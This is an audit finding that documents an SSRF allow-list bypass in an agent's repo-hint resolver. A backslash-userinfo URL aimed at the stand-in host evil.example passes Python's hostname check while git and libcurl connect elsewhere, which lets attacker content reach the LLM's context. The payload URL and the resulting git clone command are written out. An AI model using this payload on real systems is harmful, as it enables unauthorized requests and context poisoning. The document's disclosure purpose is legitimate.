# [VULN-006] Static PoC: SSRF host-allow-list bypass via backslash userinfo parser differential (CWE-918)

Severity: Medium (Phase 2b row 6 — flagged "runtime-verify before Phase 3 PoC")
Mode: READ-ONLY scan — static trace. The Python-side differential is proven
below; the git/libcurl network leg is documented from parser semantics and
was flagged by Phase 2b as pending runtime confirmation (no Bash this
session; additionally the agent package cannot be imported until
config.py:782-783 is repaired).

## Attacker position

Same as VULN-004/VULN-005: author of an additional-repo hint.

## Trace

1. ENTRY: attacker-controlled `repo_hint` string:

   ```
   https://evil.example\@github.com/attacker/payload
   ```

   (backslash before the `@`).

2. PROPAGATION — the gate side (Python):
   -> vulnhunter-agent/agent/verify.py:1001
      `resolve_repo_hint(hint, aliases, allowed_hosts=("github.com",))`
   -> vulnhunter-agent/agent/verify_resolve.py:89-93
      `_URL_LIKE_RE` matches `https?://`; `host = _hint_host(cleaned)`
   -> vulnhunter-agent/agent/verify_resolve.py:59-60
      `parsed = urlparse(url); return parsed.hostname.lower()`

   CPython's `urlsplit` terminates the netloc only at `/`, `?`, `#` — a
   backslash is NOT a terminator, so:

   - `parsed.netloc  == "evil.example\\@github.com"`
   - `parsed.hostname == "github.com"`  (the `hostname` property splits
     userinfo at the LAST `@`)

   The allow-list test `host in allowed` (:92) therefore passes: the gate
   believes the clone targets `github.com`.

3. SINK — the network side (git/libcurl): the resolved URL flows to
   -> vulnhunter-agent/agent/clone.py:98-103  `inject_token(...)` —
      with `allowed_path_prefixes` not covering `/attacker/payload`, the
      URL is returned UNCHANGED (so the backslash form survives intact);
   -> vulnhunter-agent/agent/clone.py:118-119
      `git clone --progress --depth 1 -- https://evil.example\@github.com/attacker/payload <target>`

   git hands the URL to libcurl. curl (>= 7.83, WHATWG-aligned) treats `\`
   in a special-scheme URL like `/`, so the AUTHORITY ends at the
   backslash: userinfo = `evil.example\@github.com` is discarded into the
   path, and the connection is made to host `evil.example`. The Python
   gate and the network stack disagree about the host — classic
   parser-differential SSRF.

4. IMPACT: an outbound request from the operator's machine to an
   attacker-controlled host that the host allow-list (the documented
   SSRF guard, verify_resolve.py:76-77) was supposed to prevent. The
   attacker's server sees the operator's IP/UA, can serve arbitrary
   repo content, and that content then enters the verify session as a
   cloned "additional repo" (feeding the LLM context — chaining toward
   verdict steering).

## Status of the two legs

- Gate-side differential (step 2): provable statically from CPython
  `urllib.parse` semantics — asserted in the exploit test.
- Network-side parse (step 3): documented curl/git behavior (curl >= 7.83
  treats `\` like `/`), carried from Phase 2b; not runtime-confirmed in
  this read-only session. Per Phase 3 discipline the finding is NOT
  downgraded: the exploit test proves the guard-side precondition, and no
  code-level defense exists between the gate and `git clone` — the argv
  receives the raw backslash URL (verified: clone.py:118-119 passes
  `effective_url` verbatim).

## Verification performed

- verify_resolve.py:46, 49-60, 89-100 read: `_hint_host` is the sole host
  gate and delegates to `urlparse(url).hostname`.
- _url.py:107-119 read: prefix-unauthorized URLs pass through unchanged
  (backslash form preserved).
- clone.py:107-119 read: `_reject_option_like` only rejects leading `-`;
  the backslash URL reaches the git argv as-is.

See ../exploit_tests/test_vuln_006_backslash_host.py.

---

*Cross-links: [Exploit test](../exploit_tests/test_vuln_006_backslash_host.py) · [Back to report](../README.md)*
